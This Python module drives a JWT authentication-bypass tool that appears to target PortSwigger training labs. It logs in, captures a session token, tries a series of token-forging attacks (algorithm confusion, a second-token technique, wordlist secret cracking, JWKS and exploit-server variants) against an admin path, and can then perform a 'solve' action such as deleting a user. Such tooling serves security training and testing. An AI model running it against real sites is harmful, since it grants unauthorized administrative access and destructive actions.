"""Orchestration: login -> capture token -> try attacks -> oracle -> report."""
from __future__ import annotations

import re
from dataclasses import dataclass, field
from typing import Any

import httpx

from .attacks import ALL_ATTACKS, Context
from .jwt_codec import JWT
from .oracle import Oracle
from .report import AttemptRecord, RunReport


# --------------------------------------------------------------------------- #
# profile model                                                                #
# --------------------------------------------------------------------------- #
@dataclass
class Profile:
    name: str
    base_url: str
    protected_path: str = "/admin"
    cookie_name: str = "session"
    send_as: str = "cookie"
    header_name: str = "Authorization"
    success_regex: str | None = None
    success_status: int | None = None
    failure_regex: str | None = None
    tamper_claims: dict[str, Any] = field(default_factory=dict)
    exploit_server_url: str | None = None
    jwks_paths: list[str] | None = None
    need_second_token: bool = False
    # login
    login: dict[str, Any] | None = None
    # optional final action performed with the winning token to flip lab to solved
    solve_action: dict[str, Any] | None = None
    solved_regex: str | None = r"is-solved|Congratulations|solved the lab"

    @classmethod
    def from_dict(cls, d: dict[str, Any]) -> "Profile":
        known = {f for f in cls.__dataclass_fields__}  # type: ignore
        return cls(**{k: v for k, v in d.items() if k in known})


# --------------------------------------------------------------------------- #
# login                                                                        #
# --------------------------------------------------------------------------- #
def _extract(regex: str, text: str) -> str | None:
    m = re.search(regex, text)
    return m.group(1) if m else None


def perform_login(client: httpx.Client, base_url: str, login: dict[str, Any],
                  cookie_name: str, log) -> str | None:
    """POST credentials; return the token found in the named cookie."""
    base = base_url.rstrip("/")
    path = login.get("path", "/login")
    method = login.get("method", "POST").upper()
    data = dict(login.get("fields", {}))

    # CSRF handshake (PortSwigger login forms use a hidden csrf token)
    csrf_regex = login.get("csrf_regex")
    csrf_field = login.get("csrf_field", "csrf")
    if csrf_regex:
        r = client.get(base + path)
        token = _extract(csrf_regex, r.text)
        if token:
            data[csrf_field] = token
            log(f"[login] csrf={token}")

    if method == "POST":
        client.post(base + path, data=data, follow_redirects=True)
    else:
        client.get(base + path, params=data, follow_redirects=True)

    tok = client.cookies.get(cookie_name)
    if tok:
        log(f"[login] captured {cookie_name} cookie ({len(tok)} chars)")
    return tok


def fresh_login_token(profile: Profile, proxy: str | None, verify: bool, log) -> str | None:
    """New cookie jar -> new token (used to collect a 2nd token for sig2n)."""
    with _make_client(proxy, verify) as c:
        if not profile.login:
            return None
        return perform_login(c, profile.base_url, profile.login, profile.cookie_name, log)


# --------------------------------------------------------------------------- #
# client                                                                       #
# --------------------------------------------------------------------------- #
def _make_client(proxy: str | None, verify: bool) -> httpx.Client:
    kwargs: dict[str, Any] = {"timeout": 30, "verify": verify, "follow_redirects": False}
    if proxy:
        kwargs["proxy"] = proxy
    return httpx.Client(**kwargs)


# --------------------------------------------------------------------------- #
# main run                                                                     #
# --------------------------------------------------------------------------- #
def run_profile(profile: Profile, token: str | None = None, proxy: str | None = None,
                verify: bool = True, log=lambda *_: None,
                wordlist: str | None = None) -> RunReport:
    client = _make_client(proxy, verify)
    report = RunReport(target=profile.base_url, protected_path=profile.protected_path)

    # 1) obtain a starting token
    if token is None and profile.login:
        token = perform_login(client, profile.base_url, profile.login,
                              profile.cookie_name, log)
    if not token:
        log("[!] no token: provide --token or a working login block")
        return report

    jwt = JWT.parse(token)
    report.original_header = jwt.header
    report.original_payload = jwt.payload
    log(f"[*] token alg={jwt.alg!r} claims={list(jwt.payload)}")

    # 2) collect a second token if the profile needs it (algorithm-confusion-no-key)
    extra_tokens: list[str] = []
    if profile.need_second_token:
        t2 = fresh_login_token(profile, proxy, verify, log)
        if t2 and t2 != token:
            extra_tokens.append(t2)
            log("[*] collected a second token for sig2n")
        else:
            log("[!] could not collect a distinct second token")

    # 3) build context + oracle
    ctx = Context(
        base_url=profile.base_url,
        client=client,
        tamper_claims=profile.tamper_claims,
        extra_tokens=extra_tokens,
        exploit_server_url=profile.exploit_server_url,
        wordlist=wordlist,
        jwks_paths=profile.jwks_paths or Context.__dataclass_fields__["jwks_paths"].default_factory(),  # type: ignore
        log=log,
    )
    oracle = Oracle(
        client=client, base_url=profile.base_url, protected_path=profile.protected_path,
        cookie_name=profile.cookie_name, success_regex=profile.success_regex,
        success_status=profile.success_status, failure_regex=profile.failure_regex,
        send_as=profile.send_as, header_name=profile.header_name,
    )

    # 4) try attacks in registry order
    for attack in ALL_ATTACKS:
        try:
            if not attack.applicable(jwt, ctx):
                continue
        except Exception as e:  # noqa: BLE001
            log(f"[{attack.name}] applicable() error: {e}")
            continue
        log(f"[*] trying {attack.name}: {attack.description}")
        try:
            candidates = attack.forge(jwt, ctx)
        except Exception as e:  # noqa: BLE001
            log(f"[{attack.name}] forge() error: {e}")
            continue
        for cand in candidates:
            try:
                ev = oracle.test(cand.token)
            except Exception as e:  # noqa: BLE001
                log(f"[{attack.name}] oracle error: {e}")
                continue
            report.attempts.append(AttemptRecord(
                attack=cand.attack, note=cand.note, success=ev.success,
                status=ev.status, matched=ev.matched))
            if ev.success:
                log(f"[+] SUCCESS via {cand.attack} ({cand.note}) -> HTTP {ev.status}")
                report.winning_attack = cand.attack
                report.winning_token = cand.token
                report.evidence_snippet = ev.snippet
                _maybe_solve(profile, oracle, client, cand.token, report, log)
                client.close()
                return report

    log("[-] no attack produced access")
    client.close()
    return report


def _maybe_solve(profile: Profile, oracle: Oracle, client: httpx.Client,
                 token: str, report: RunReport, log) -> None:
    """Optionally perform the lab's 'solve' action (e.g. delete carlos) and
    confirm the solved banner."""
    if not profile.solve_action:
        return
    act = profile.solve_action
    url = profile.base_url.rstrip("/") + act["path"]
    method = act.get("method", "GET").upper()
    kwargs: dict[str, Any] = {}
    if profile.send_as == "cookie":
        kwargs["cookies"] = {profile.cookie_name: token}
    else:
        kwargs["headers"] = {profile.header_name: token}
    log(f"[*] solve action: {method} {url}")
    if method == "POST":
        r = client.post(url, follow_redirects=True, **kwargs)
    else:
        r = client.get(url, follow_redirects=True, **kwargs)
    if profile.solved_regex and re.search(profile.solved_regex, r.text, re.I):
        report.solved = True
        log("[+] lab shows SOLVED")
    else:
        # re-check the lab home page for the solved banner
        home = client.get(profile.base_url, **kwargs)
        if profile.solved_regex and re.search(profile.solved_regex, home.text, re.I):
            report.solved = True
            log("[+] lab shows SOLVED")
